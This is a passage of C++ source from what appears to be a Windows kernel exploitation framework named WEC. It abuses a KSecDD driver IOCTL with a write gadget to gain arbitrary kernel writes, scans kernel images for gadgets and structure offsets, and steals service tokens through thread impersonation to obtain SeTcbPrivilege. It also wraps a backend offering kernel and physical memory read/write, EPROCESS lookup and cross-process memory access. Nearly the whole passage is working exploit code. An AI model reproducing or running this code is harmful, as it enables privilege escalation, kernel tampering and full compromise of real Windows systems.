            fr.Function = (PVOID)this->m_write_gadget_addr;
            fr.Argument = (PVOID)&fr.UNK3;
            fr.UNK1 = (PVOID)0;
            fr.UNK2 = (PVOID)0x0;
            fr.UNK3 = (PVOID)(Address - 0x2078);
            fr.UNK4 = (LPVOID)0;
            fr.UNK5 = (LPVOID)Value;
            fr.UNK6 = (LPVOID)0;
            fr.UNK7 = (LPVOID)0;

            req.FunctionReturn = &fr;
            if (!this->ioctl_ipc_set_function_return(&req))
                return FALSE;
            return TRUE;
        }

        BOOL fix_bsod() {
            FUNCTION_RETURN fr = { 0 };
            SET_FUNCTION_RETURN_REQ req = { 0 };
            if (!this->check_initialized())
                return FALSE;

            fr.Function = (PVOID)this->m_write_gadget_addr;
            fr.Argument = (PVOID)&fr.UNK3;
            fr.UNK1 = (PVOID)0;
            fr.UNK2 = (PVOID)0x0;
            fr.UNK3 = (PVOID)(this->m_lookaside_addr + 0x38 - 0x2078);
            fr.UNK4 = (LPVOID)0;
            fr.UNK5 = (LPVOID)this->m_ret0_addr;
            fr.UNK6 = (LPVOID)0;
            fr.UNK7 = (LPVOID)0;

            req.FunctionReturn = &fr;
            if (!this->ioctl_ipc_set_function_return(&req))
                return FALSE;
            return TRUE;
        }

        BOOL check_initialized() { return m_initialized; }

        BOOL set_lsa_initialized_event(IN LPCWSTR Event) {
            BOOL bResult = FALSE;
            HANDLE hEvent = NULL;
            UNICODE_STRING usEventPath = { 0 };
            OBJECT_ATTRIBUTES oa = { 0 };

            RtlInitUnicodeString(&usEventPath, Event);
            InitializeObjectAttributes(&oa, &usEventPath, OBJ_CASE_INSENSITIVE, NULL, NULL);

            NTSTATUS status = NtOpenEvent(&hEvent, EVENT_MODIFY_STATE, &oa);
            if (!NT_SUCCESS(status)) goto exit;

            status = NtSetEvent(hEvent, NULL);
            if (!NT_SUCCESS(status)) goto exit;

            bResult = TRUE;
        exit:
            if (hEvent) NtClose(hEvent);
            return bResult;
        }

        BOOL open_device(IN LPCWSTR Name, OUT PHANDLE Device) {
            BOOL bResult = FALSE;
            UNICODE_STRING usDevicePath = {};
            OBJECT_ATTRIBUTES oa = {};
            IO_STATUS_BLOCK iosb = {};
            HANDLE hDevice = NULL;
            FILE_IO_COMPLETION_NOTIFICATION_INFORMATION FileInformation = { 0 };

            *Device = NULL;
            RtlInitUnicodeString(&usDevicePath, Name);
            InitializeObjectAttributes(&oa, &usDevicePath, OBJ_CASE_INSENSITIVE, NULL, NULL);

            NTSTATUS status = NtOpenFile(&hDevice, GENERIC_READ | GENERIC_WRITE, &oa, &iosb, FILE_SHARE_READ | FILE_SHARE_WRITE, 0);
            if (!NT_SUCCESS(status)) goto exit;

            FileInformation.Flags = FILE_SKIP_SET_EVENT_ON_HANDLE | FILE_SKIP_SET_USER_EVENT_ON_FAST_IO;
            status = NtSetInformationFile(hDevice, &iosb, &FileInformation, sizeof(FileInformation), (FILE_INFORMATION_CLASS)FileIoCompletionNotificationInformation);
            if (!NT_SUCCESS(status)) goto exit;

            *Device = hDevice;
            bResult = TRUE;
        exit:
            if (!bResult && hDevice) NtClose(hDevice);
            return bResult;
        }

        BOOL device_ioctl(IN HANDLE Device, IN DWORD IoControlCode, IN LPVOID InBuffer, IN DWORD InBufferSize, OUT LPVOID OutBuffer, IN DWORD OutBufferSize) {
            IO_STATUS_BLOCK iosb = {};
            return NT_SUCCESS(NtDeviceIoControlFile(Device, NULL, NULL, NULL, &iosb, IoControlCode, InBuffer, InBufferSize, OutBuffer, OutBufferSize));
        }

        BOOL ioctl_connect_lsa() {
            DWORD dwLsapSystemProcessId = 0;
            return device_ioctl(m_device, IOCTL_KSEC_CONNECT_LSA, NULL, 0, &dwLsapSystemProcessId, sizeof(dwLsapSystemProcessId));
        }

        BOOL ioctl_ipc_set_function_return(IN PSET_FUNCTION_RETURN_REQ Request) {
            return device_ioctl(m_device, IOCTL_KSEC_IPC_SET_FUNCTION_RETURN, Request, sizeof(*Request), NULL, 0);
        }

        BOOL find_kernel_module_base(_In_ LPCSTR ModuleName, _Inout_ PULONG_PTR ModuleAddress) {
            BOOL bResult = FALSE;
            ULONG size = 0;
            PRTL_PROCESS_MODULES pModules = NULL;

            NTSTATUS status = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)SystemModuleInformation, NULL, 0, &size);
            if (status != STATUS_INFO_LENGTH_MISMATCH) goto exit;

            if (!(pModules = (PRTL_PROCESS_MODULES)malloc(size))) goto exit;
            memset(pModules, 0, size);
            status = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)SystemModuleInformation, pModules, size, &size);
            if (!NT_SUCCESS(status)) goto exit;

            for (ULONG i = 0; i < pModules->NumberOfModules; i++) {
                RTL_PROCESS_MODULE_INFORMATION Module = pModules->Modules[i];
                if (_stricmp(ModuleName, (PCHAR)Module.FullPathName + Module.OffsetToFileName) == 0) {
                    *ModuleAddress = (ULONG_PTR)Module.ImageBase;
                    bResult = TRUE;
                    break;
                }
            }

        exit:
            if (pModules) free(pModules);
            return bResult;
        }

        BOOL enum_module_sections(_In_ HMODULE Module, _Inout_ std::vector<ImageSectionHeaderInfo>& SectionList) {
            SectionList.clear();
            auto pNtHeaders = RtlImageNtHeader(Module);
            if (!pNtHeaders) return FALSE;

            for (DWORD i = 0; i < pNtHeaders->FileHeader.NumberOfSections; i++) {
                PIMAGE_SECTION_HEADER pSectionHeader = (PIMAGE_SECTION_HEADER)((PBYTE)pNtHeaders + sizeof(*pNtHeaders) + i * sizeof(IMAGE_SECTION_HEADER));
                ImageSectionHeaderInfo ish{};
                memcpy(ish.Name, pSectionHeader->Name, sizeof(pSectionHeader->Name));
                ish.VirtualAddress = pSectionHeader->VirtualAddress;
                ish.VirtualSize = pSectionHeader->Misc.VirtualSize;
                ish.Characteristics = pSectionHeader->Characteristics;
                SectionList.push_back(ish);
            }
            return SectionList.size() == pNtHeaders->FileHeader.NumberOfSections;
        }

        BOOL find_module_section(_In_ HMODULE Module, _In_ LPCSTR SectionName, _Inout_ ImageSectionHeaderInfo& Section) {
            BOOL bResult = FALSE;
            std::vector<ImageSectionHeaderInfo> sections;
            if (!enum_module_sections(Module, sections)) goto exit;
            for (auto& section : sections) {
                if (_stricmp(SectionName, section.Name) == 0) {
                    Section = section;
                    bResult = TRUE;
                    break;
                }
            }
        exit:
            return bResult;
        }

        BOOL is_writable_address(_In_ HMODULE Module, _In_ ULONG_PTR Address) {
            BOOL bResult = FALSE;
            std::vector<ImageSectionHeaderInfo> sections;
            ULONG_PTR pSectionStart, pSectionEnd;
            if (!enum_module_sections(Module, sections)) goto exit;
            for (auto& section : sections) {
                pSectionStart = (ULONG_PTR)Module + section.VirtualAddress;
                pSectionEnd = pSectionStart + section.VirtualSize;
                if (Address >= pSectionStart && Address < pSectionEnd) {
                    if (section.Characteristics & IMAGE_SCN_MEM_WRITE) {
                        bResult = TRUE;
                        break;
                    }
                }
            }
        exit:
            return bResult;
        }

        BOOL find_pattern_offset(_In_ LPVOID Buffer, _In_ DWORD BufferSize, _In_ PBYTE Pattern, _In_ DWORD PatternSize, _Out_ PDWORD PatternOffset) {
            BOOL bResult = FALSE;
            *PatternOffset = 0;
            for (DWORD i = 0; i < BufferSize - PatternSize; i++) {
                PVOID pCurrentAddress = (PVOID)((ULONG_PTR)Buffer + i);
                if (memcmp((PBYTE)pCurrentAddress, Pattern, PatternSize) == 0) {
                    *PatternOffset = i;
                    bResult = TRUE;
                    break;
                }
            }
            return bResult;
        }

        BOOL find_pattern_in_code(_In_ LPCWSTR Module, _In_ PBYTE Pattern, _In_ DWORD PatternSize,
            _Out_ DWORD* SectionVA, _Out_ DWORD* SectionSize, _Out_ DWORD* PatternOff, _Out_ HMODULE* OutModule) {
            *SectionVA = 0; *SectionSize = 0; *PatternOff = 0; *OutModule = NULL;
            auto hModule = LoadLibraryExW(Module, NULL, DONT_RESOLVE_DLL_REFERENCES);
            if (!hModule) return FALSE;

            std::vector<ImageSectionHeaderInfo> sections;
            if (!enum_module_sections(hModule, sections)) { FreeLibrary(hModule); return FALSE; }

            for (auto& section : sections) {
                if (section.Characteristics & (IMAGE_SCN_MEM_EXECUTE | IMAGE_SCN_CNT_CODE)) {
                    auto base = (ULONG_PTR)hModule + section.VirtualAddress;
                    DWORD off = 0;
                    if (find_pattern_offset((LPVOID)base, section.VirtualSize, Pattern, PatternSize, &off)) {
                        *SectionVA = section.VirtualAddress;
                        *SectionSize = section.VirtualSize;
                        *PatternOff = off;
                        *OutModule = hModule;
                        return TRUE;
                    }
                }
            }
            FreeLibrary(hModule);
            return FALSE;
        }

        BOOL find_gadget_offset(_In_ HMODULE Module, _In_ PBYTE Gadget,
            _In_ DWORD GadgetSize, _Out_ PDWORD GadgetOffset) {
            *GadgetOffset = 0;
            if (!Module || !Gadget || !GadgetSize) return FALSE;
            std::vector<ImageSectionHeaderInfo> sections;
            if (!enum_module_sections(Module, sections)) return FALSE;
            for (const auto& section : sections) {
                if (!(section.Characteristics &
                    (IMAGE_SCN_MEM_EXECUTE | IMAGE_SCN_CNT_CODE)))
                    continue;
                DWORD pattern_offset = 0;
                if (find_pattern_offset(
                        reinterpret_cast<void*>(
                            reinterpret_cast<uintptr_t>(Module) +
                            section.VirtualAddress),
                        section.VirtualSize, Gadget, GadgetSize,
                        &pattern_offset)) {
                    *GadgetOffset = section.VirtualAddress + pattern_offset;
                    return TRUE;
                }
            }
            return FALSE;
        }

        BOOL find_ref_offset(_In_ LPCWSTR Module, _In_ PBYTE Gadget, _In_ DWORD GadgetSize, _Out_ PDWORD GadgetOffset) {
            DWORD sectionVA, sectionSize, patternOff;
            HMODULE hModule;
            *GadgetOffset = 0;
            if (!find_pattern_in_code(Module, Gadget, GadgetSize, &sectionVA, &sectionSize, &patternOff, &hModule))
                return FALSE;

            auto base = (ULONG_PTR)hModule + sectionVA;
            DWORD limit = sectionSize - patternOff - 7;
            int walked = 0;
            while ((DWORD)walked < limit &&
                (((BYTE*)(base + patternOff + walked))[0] != 0x48 ||
                    ((BYTE*)(base + patternOff + walked))[1] != 0x8d ||
                    ((BYTE*)(base + patternOff + walked))[2] != 0x0d))
                walked++;

            if ((DWORD)walked >= limit) {
                FreeLibrary(hModule);
                return FALSE;
            }

            int32_t disp = *(int32_t*)(base + patternOff + walked + 3);
            *GadgetOffset = sectionVA + patternOff + walked + disp + 7;
            FreeLibrary(hModule);
            return TRUE;
        }

        static bool decode_qword_member(const uint8_t* code,
                                        uint32_t& offset) noexcept {
            offset = 0;
            if (!code || code[0] != 0x48 || code[1] != 0x8B)
                return false;
            if (code[2] == 0x81 && code[7] == 0xC3) {
                memcpy(&offset, code + 3, sizeof(offset));
                return true;
            }
            if (code[2] == 0x41 && code[4] == 0xC3) {
                offset = code[3];
                return true;
            }
            return false;
        }

        static bool decode_initial_stack(const uint8_t* code,
                                         uint32_t& offset) noexcept {
            offset = 0;
            if (!code) return false;
            for (size_t i = 0; i != 24; ++i) {
                if (code[i] != 0x48 || code[i + 1] != 0x8B)
                    continue;
                if (code[i + 2] == 0x40 && code[i + 4] == 0xC3) {
                    offset = code[i + 3];
                    return true;
                }
                if (code[i + 2] == 0x80 && code[i + 7] == 0xC3) {
                    memcpy(&offset, code + i + 3, sizeof(offset));
                    return true;
                }
            }
            return false;
        }

        static bool decode_terminating_flag(const uint8_t* code,
                                            uint32_t& offset,
                                            uint32_t& mask) noexcept {
            offset = mask = 0;
            if (!code || code[0] != 0x8B) return false;
            if (code[1] == 0x81 && code[6] == 0x24 && code[8] == 0xC3) {
                memcpy(&offset, code + 2, sizeof(offset));
                mask = code[7];
                return mask != 0;
            }
            if (code[1] == 0x81 && code[6] == 0x83 &&
                code[7] == 0xE0 && code[9] == 0xC3) {
                memcpy(&offset, code + 2, sizeof(offset));
                mask = code[8];
                return mask != 0;
            }
            if (code[1] == 0x41 && code[3] == 0x24 && code[5] == 0xC3) {
                offset = code[2];
                mask = code[4];
                return mask != 0;
            }
            if (code[1] == 0x41 && code[3] == 0x83 &&
                code[4] == 0xE0 && code[6] == 0xC3) {
                offset = code[2];
                mask = code[5];
                return mask != 0;
            }
            return false;
        }

        static bool resolve_kernel_thread_layout(
            HMODULE kernel, kernel_thread_layout_info& layout) noexcept {
            layout = {};
            if (!kernel) return false;
            const auto exported = [kernel](const char* name) noexcept {
                return reinterpret_cast<const uint8_t*>(
                    GetProcAddress(kernel, name));
            };
            const auto base = reinterpret_cast<uintptr_t>(kernel);
            const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(base);
            if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0 ||
                dos->e_lfanew >= 0x1000)
                return false;
            const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(
                base + static_cast<uint32_t>(dos->e_lfanew));
            if (nt->Signature != IMAGE_NT_SIGNATURE ||
                nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
                return false;
            if (!decode_qword_member(exported("PsGetThreadProcessId"),
                                     layout.process_id) ||
                !decode_qword_member(exported("PsGetThreadId"),
                                     layout.thread_id) ||
                !decode_qword_member(exported("PsGetThreadTeb"),
                                     layout.teb) ||
                !decode_initial_stack(exported("IoGetInitialStack"),
                                      layout.initial_stack) ||
                !decode_terminating_flag(exported("PsIsThreadTerminating"),
                                         layout.terminating_flags,
                                         layout.terminating_mask))
                return false;
            const auto valid_qword = [](uint32_t offset) noexcept {
                return offset && offset < 0x1000 && !(offset & 7);
            };
            if (!valid_qword(layout.process_id) ||
                !valid_qword(layout.thread_id) ||
                !valid_qword(layout.initial_stack) ||
                !valid_qword(layout.teb) ||
                layout.thread_id == layout.process_id ||
                layout.terminating_flags >= 0x1000 ||
                (layout.terminating_flags & 3) ||
                !layout.terminating_mask)
                return false;
            layout.timestamp = nt->FileHeader.TimeDateStamp;
            layout.checksum = nt->OptionalHeader.CheckSum;
            layout.image_size = nt->OptionalHeader.SizeOfImage;
            return layout.valid();
        }

        BOOL resolve_kernel_export(_In_ HMODULE hKernel, _In_ LPCSTR ExportName, _Out_ PDWORD Offset) {
            *Offset = 0;
            auto result = (uintptr_t)GetProcAddress(hKernel, ExportName);
            if (!result) return FALSE;
            *Offset = (DWORD)(result - (uintptr_t)hKernel);
            return TRUE;
        }

        static BOOL enable_privilege(_In_opt_ HANDLE Token, _In_ LPCWSTR Privilege) {
            return adjust_privilege(Token, Privilege, SE_PRIVILEGE_ENABLED);
        }

        static void disable_privilege(_In_opt_ HANDLE Token, _In_ LPCWSTR Privilege) {
            adjust_privilege(Token, Privilege, 0);
        }

        static void remove_privilege(_In_opt_ HANDLE Token, _In_ LPCWSTR Privilege) {
            adjust_privilege(Token, Privilege, SE_PRIVILEGE_REMOVED);
        }

        static BOOL adjust_privilege(_In_opt_ HANDLE Token, _In_ LPCWSTR Privilege, _In_ DWORD Attributes) {
            BOOL bResult = FALSE;
            HANDLE hToken = Token;
            LUID luid = {};

            if (!hToken) {
                if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, &hToken))
                    return FALSE;
            }

            if (!LookupPrivilegeValueW(NULL, Privilege, &luid)) {
                if (!Token) CloseHandle(hToken);
                return FALSE;
            }

            TOKEN_PRIVILEGES tp = {};
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Luid = luid;
            tp.Privileges[0].Attributes = Attributes;
            AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
            bResult = (GetLastError() == ERROR_SUCCESS);

            if (!Token) CloseHandle(hToken);
            return bResult;
        }

        static BOOL query_service_process_id(_In_ LPCWSTR Service, _Out_ PDWORD ProcessId) {
            BOOL bResult = FALSE;
            SC_HANDLE hSCM = NULL, hService = NULL;
            SERVICE_STATUS_PROCESS ssp = { 0 };
            DWORD dwBytesNeeded = 0;

            *ProcessId = 0;
            if (!(hSCM = OpenSCManagerW(NULL, L"ServicesActive", SC_MANAGER_CONNECT))) goto exit;
            if (!(hService = OpenServiceW(hSCM, Service, SERVICE_QUERY_STATUS))) goto exit;
            if (!QueryServiceStatusEx(hService, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssp, sizeof(ssp), &dwBytesNeeded)) goto exit;

            *ProcessId = ssp.dwProcessId;
            bResult = TRUE;

        exit:
            if (hService) CloseServiceHandle(hService);
            if (hSCM) CloseServiceHandle(hSCM);
            return bResult;
        }

        static BOOL open_service_token(_In_ LPCWSTR Service, _Out_ PHANDLE Token) {
            DWORD dwServicePid = 0;
            SECURITY_QUALITY_OF_SERVICE sqos = { 0 };
            *Token = NULL;
            if (!query_service_process_id(Service, &dwServicePid) ||
                !dwServicePid)
                return FALSE;

            sqos.Length = sizeof(sqos);
            sqos.ImpersonationLevel = SecurityImpersonation;

            for (unsigned pass = 0; pass != 4; ++pass) {
                HANDLE snapshot = CreateToolhelp32Snapshot(
                    TH32CS_SNAPTHREAD, 0);
                if (snapshot == INVALID_HANDLE_VALUE) {
                    SwitchToThread();
                    continue;
                }
                THREADENTRY32 thread{sizeof(thread)};
                BOOL more = Thread32First(snapshot, &thread);
                while (more) {
                    if (thread.th32OwnerProcessID == dwServicePid) {
                        HANDLE source = OpenThread(
                            THREAD_DIRECT_IMPERSONATION, FALSE,
                            thread.th32ThreadID);
                        if (source) {
                            const NTSTATUS status = NtImpersonateThread(
                                GetCurrentThread(), source, &sqos);
                            CloseHandle(source);
                            if (NT_SUCCESS(status)) {
                                HANDLE token = NULL;
                                const BOOL opened = OpenThreadToken(
                                    GetCurrentThread(), MAXIMUM_ALLOWED,
                                    FALSE, &token);
                                RevertToSelf();
                                if (opened && token) {
                                    CloseHandle(snapshot);
                                    *Token = token;
                                    return TRUE;
                                }
                            } else {
                                RevertToSelf();
                            }
                        }
                    }
                    more = Thread32Next(snapshot, &thread);
                }
                CloseHandle(snapshot);
                SwitchToThread();
            }
            return FALSE;
        }

        static BOOL impersonate_token(_In_ HANDLE Token) {
            return SetThreadToken(nullptr, Token);
        }

        static bool token_has_enabled_privilege(
            HANDLE token, LPCWSTR privilege) {
            if (!token || !privilege) return false;
            LUID luid{};
            if (!LookupPrivilegeValueW(nullptr, privilege, &luid))
                return false;
            DWORD bytes = 0;
            GetTokenInformation(token, TokenPrivileges, nullptr, 0, &bytes);
            if (!bytes) return false;
            auto* privileges = static_cast<TOKEN_PRIVILEGES*>(malloc(bytes));
            if (!privileges) return false;
            const BOOL queried = GetTokenInformation(
                token, TokenPrivileges, privileges, bytes, &bytes);
            bool enabled = false;
            if (queried) {
                for (DWORD i = 0; i < privileges->PrivilegeCount; ++i) {
                    const auto& item = privileges->Privileges[i];
                    if (item.Luid.LowPart == luid.LowPart &&
                        item.Luid.HighPart == luid.HighPart) {
                        enabled = (item.Attributes & SE_PRIVILEGE_ENABLED) != 0;
                        break;
                    }
                }
            }
            free(privileges);
            return enabled;
        }

        static bool current_setup_token_ready() {
            HANDLE token = NULL;
            if (!OpenThreadToken(GetCurrentThread(), TOKEN_QUERY,
                                 FALSE, &token))
                return false;
            TOKEN_TYPE type = TokenPrimary;
            SECURITY_IMPERSONATION_LEVEL level = SecurityAnonymous;
            DWORD bytes = 0;
            const bool identity =
                GetTokenInformation(token, TokenType, &type,
                                    sizeof(type), &bytes) &&
                type == TokenImpersonation &&
                GetTokenInformation(token, TokenImpersonationLevel, &level,
                                    sizeof(level), &bytes) &&
                level >= SecurityImpersonation;
            const bool privileges = identity &&
                token_has_enabled_privilege(token, L"SeTcbPrivilege") &&
                token_has_enabled_privilege(token,
                                            L"SeLockMemoryPrivilege");
            CloseHandle(token);
            return privileges;
        }

        void report_token_failure() noexcept {
            if (token_failure_reported_)
                return;
            token_failure_reported_ = true;
            MessageBoxW(nullptr, L"Token failure, reboot PC", L"Framework",
                        MB_OK | MB_ICONERROR | MB_SYSTEMMODAL);
        }

        static BOOL revert_impersonation() {
            return RevertToSelf();
        }

        BOOL fork_into_silo(_In_ HANDLE ServerSilo, _Out_ LPPROCESS_INFORMATION ProcessInformation) {
            HANDLE hJobList[1] = { 0 };
            HANDLE hProcess, hThread;
            PS_CREATE_INFO ci = { 0 };
            const DWORD dwAttributeCount = 1;
            const SIZE_T attributeListSize = sizeof(PS_ATTRIBUTE_LIST) + ((SIZE_T)dwAttributeCount - 1) * sizeof(PS_ATTRIBUTE);

            *ProcessInformation = { 0 };
            ci.Size = sizeof(ci);

            PPS_ATTRIBUTE_LIST pAttributeList = (PPS_ATTRIBUTE_LIST)malloc(attributeListSize);
            if (!pAttributeList) return FALSE;
            memset(pAttributeList, 0, attributeListSize);
            hJobList[0] = ServerSilo;

            pAttributeList->TotalLength = attributeListSize;
            pAttributeList->Attributes[0].Attribute = PS_ATTRIBUTE_JOB_LIST;
            pAttributeList->Attributes[0].Size = sizeof(hJobList);
            pAttributeList->Attributes[0].ValuePtr = &hJobList;

            NTSTATUS status = NtCreateUserProcess(&hProcess, &hThread, MAXIMUM_ALLOWED, MAXIMUM_ALLOWED, NULL, NULL, PROCESS_CREATE_FLAGS_INHERIT_HANDLES, 0, NULL, &ci, pAttributeList);
            free(pAttributeList);

            if (!NT_SUCCESS(status)) {
                last_error = wec_error::fork_ntstatus;
                return FALSE;
            }

            if (status == STATUS_SUCCESS) {
                ProcessInformation->hProcess = hProcess;
                ProcessInformation->hThread = hThread;
                ProcessInformation->dwProcessId = GetProcessId(hProcess);
                ProcessInformation->dwThreadId = GetThreadId(hThread);
            }
            return TRUE;
        }

    }; // class WEC

    // Locate the offset within SHCore.dll that holds a pointer to its shared memory section
    static uint64_t load_offset_shcore_shared_memory(uint64_t* shared_memory) {
        // Force SHCore to initialize its shared memory mapping
        WCHAR dummy[MAX_PATH];
        SHGetFolderPathW(NULL, CSIDL_DESKTOP, NULL, SHGFP_TYPE_CURRENT, dummy);

        auto shcore = (uint8_t*)LoadLibraryA("SHCore.dll");
        if (!shcore) return 0;

        MEMORY_BASIC_INFORMATION mbi{};

        // Scan process memory for SHCore's shared memory section
        for (uint8_t* addr = nullptr; VirtualQuery(addr, &mbi, sizeof(mbi)); addr += mbi.RegionSize) {
            if (mbi.State != MEM_COMMIT || mbi.Protect != PAGE_READWRITE ||
                mbi.RegionSize != 0x1000 || mbi.Type != MEM_MAPPED)
                continue;

            // Found candidate — now scan SHCore's writable sections for a pointer to it
            MEMORY_BASIC_INFORMATION mbi2{};
            int section = 0;
            for (uint8_t* addr2 = shcore; section < 9 && VirtualQuery(addr2, &mbi2, sizeof(mbi2)); addr2 += mbi2.RegionSize, section++) {
                if (mbi2.Type != MEM_IMAGE || mbi2.Protect != PAGE_READWRITE)
                    continue;

                for (size_t i = 0; i < mbi2.RegionSize; i += sizeof(uintptr_t)) {
                    if (*(uintptr_t*)(addr2 + i) == (uintptr_t)mbi.BaseAddress) {
                        *shared_memory = (uintptr_t)mbi.BaseAddress;
                        return (uint64_t)(addr2 + i) - (uint64_t)shcore;
                    }
                }
            }
        }
        return 0;
    }

} // namespace wec

// WEC owns the existing Sentinel implementation. Callers include WEC.hpp and
// use WEC's wrappers; BitmapSentinel.hpp remains unchanged.
#include "BitmapSentinel.hpp"

namespace wec {
namespace detail {

    inline bitmap::Sentinel*& bitmap_backend_slot() noexcept {
        static bitmap::Sentinel* backend = nullptr;
        return backend;
    }

    inline WEC*& bitmap_owner_slot() noexcept {
        static WEC* owner = nullptr;
        return owner;
    }

} // namespace detail

    inline bool WEC::initialize_bitmap_backend() noexcept {
        auto*& backend = detail::bitmap_backend_slot();
        auto*& owner = detail::bitmap_owner_slot();
        bitmap_failure_ = {};

        if (backend) {
            if (owner == this && backend->initialized() &&
                has_short_lived_hyperspace() &&
                hyperspace_pml4e_absent())
                return true;
            if (owner != this) {
                bitmap_failure_.stage = 16;
                bitmap_failure_.detail = 11;
                return false;
            }
            auto* stale = backend;
            backend = nullptr;
            owner = nullptr;
            stale->destroy();
            delete stale;
        }
        if (owner && owner != this) {
            bitmap_failure_.stage = 16;
            bitmap_failure_.detail = 12;
            return false;
        }
        if (owner == this) owner = nullptr;

        constexpr uint32_t max_attempts = 5;
        constexpr DWORD retry_delays[max_attempts] = {0, 100, 250, 500, 1000};
        for (uint32_t attempt = 1; attempt <= max_attempts; ++attempt) {
            if (retry_delays[attempt - 1]) {
                GdiFlush();
                Sleep(retry_delays[attempt - 1]);
            }

            auto* candidate = new (std::nothrow) bitmap::Sentinel();
            if (!candidate) {
                bitmap_failure_.attempt = attempt;
                bitmap_failure_.max_attempts = max_attempts;
                bitmap_failure_.stage = 16;
                bitmap_failure_.detail = 13;
                bitmap_failure_.win32_error = ERROR_NOT_ENOUGH_MEMORY;
                return false;
            }
            candidate->set_attempt(attempt, max_attempts);
            const bool initialized = candidate->initialize(*this);
            bitmap_failure_ = candidate->diagnostics();

            if (initialized) {
                if (verify_hyperspace_pml4e_absent()) {
                    backend = candidate;
                    owner = this;
                    if (attempt > 1) {
                        printf("[WEC] backend recovered attempt=%u/%u os=%u "
                               "flags=0x%X states=%u checks=%u space=%u\n",
                            attempt, max_attempts, bitmap_failure_.os_build,
                            bitmap_failure_.flags, bitmap_failure_.states,
                            bitmap_failure_.manager_checks,
                            bitmap_failure_.address_space);
                    }
                    return true;
                }
                bitmap_failure_.stage = 15;
                bitmap_failure_.post_verify_failed = 1;
                candidate->destroy();
                delete candidate;
                return false;
            }

            const uint32_t failed_stage = bitmap_failure_.stage;
            delete candidate;
            if (failed_stage < 1 || failed_stage > 6 ||
                attempt == max_attempts)
                return false;
        }
        return false;
    }

    inline void WEC::shutdown_bitmap_backend() noexcept {
        auto*& backend = detail::bitmap_backend_slot();
        auto*& owner = detail::bitmap_owner_slot();
        if (!backend || owner != this) return;
        auto* current = backend;
        current->destroy();
        delete current;
        backend = nullptr;
        owner = nullptr;
    }

    inline bool WEC::bitmap_backend_ready() const noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this &&
            backend->initialized();
    }

    inline uint32_t WEC::bitmap_backend_build() const noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this ?
            backend->build() : 0;
    }

    inline uint32_t WEC::bitmap_scratch_error() const noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this ?
            backend->scratch_error() : 0;
    }

    inline uint32_t WEC::bitmap_scratch_error_stage() const noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this ?
            backend->scratch_error_stage() : 0;
    }

    inline void WEC::bitmap_begin_translation_epoch() noexcept {
        auto* backend = detail::bitmap_backend_slot();
        if (backend && detail::bitmap_owner_slot() == this)
            backend->begin_translation_epoch();
    }

    inline bool WEC::bitmap_kread(uint64_t address, void* output,
                                  size_t bytes) const noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this &&
            backend->kread(address, output, bytes);
    }

    inline bool WEC::bitmap_kread_present(uint64_t address, void* output,
                                          size_t bytes) noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this && system_dtb &&
            backend->kread_present(address, output, bytes, system_dtb);
    }

    inline bool WEC::bitmap_kwrite(uint64_t address, const void* input,
                                   size_t bytes) const noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this &&
            backend->kwrite(address, input, bytes);
    }

    inline uint64_t WEC::bitmap_translate(uint64_t address,
                                          uint64_t cr3) noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this ?
            backend->translate(address, cr3) : 0;
    }

    inline size_t WEC::bitmap_rpm(uint64_t address, void* output,
                                  size_t bytes, uint64_t cr3) noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this ?
            backend->rpm(address, output, bytes, cr3) : 0;
    }

    inline size_t WEC::bitmap_wpm(uint64_t address, const void* input,
                                  size_t bytes, uint64_t cr3) noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this ?
            backend->wpm(address, input, bytes, cr3) : 0;
    }

    inline uint64_t WEC::bitmap_find_eprocess(uint32_t pid) const noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this ?
            backend->find_eprocess(pid) : 0;
    }

    inline uint64_t WEC::bitmap_process_dtb(uint32_t pid) const noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this ?
            backend->process_dtb(pid) : 0;
    }

    inline uint64_t WEC::bitmap_process_peb(uint32_t pid) const noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this ?
            backend->process_peb(pid) : 0;
    }

    inline std::vector<module_entry> WEC::bitmap_enum_process_modules(
        uint32_t pid) noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this ?
            backend->enum_process_modules(pid) :
            std::vector<module_entry>{};
    }

    inline bool WEC::bitmap_compare_exchange_u64(
        uint64_t address, uint64_t expected, uint64_t desired,
        uint64_t cr3, uint64_t* observed) noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this &&
            backend->compare_exchange_u64(
                address, expected, desired, cr3, observed);
    }

    inline bool WEC::bitmap_exchange_u64(
        uint64_t address, uint64_t desired, uint64_t cr3,
        uint64_t* observed) noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this &&
            backend->exchange_u64(address, desired, cr3, observed);
    }

    inline bool WEC::bitmap_read_physical_u64(
        uint64_t physical, uint64_t* value) noexcept {
        auto* backend = detail::bitmap_backend_slot();
